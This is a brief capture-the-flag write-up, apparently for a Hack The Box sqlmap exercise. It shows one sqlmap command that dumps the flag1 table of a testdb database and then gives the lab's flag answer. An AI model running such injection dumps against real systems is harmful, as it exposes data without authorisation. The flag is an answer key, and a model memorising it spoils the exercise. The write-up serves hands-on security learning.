---
order: 4
---

We have one question in this question, let's go.....


![[Pasted image 20261206023607.png]]

this what we got from case 1 

![[Pasted image 20261206023630.png]]

from previous sections we know that there is testdb database and flag1 table and just we want it's content we can run this 

```bash
sqlmap -u "http://example.com?id=1" --dump -D testdb -T flag1
```

![[Pasted image 20261206024608.png]]

the answer is: <span style="color:yellow; font-size:20px;">HTB{c0n6r475_y0u_kn0w_h0w_70_run_b451c_5qlm4p_5c4n}</span> 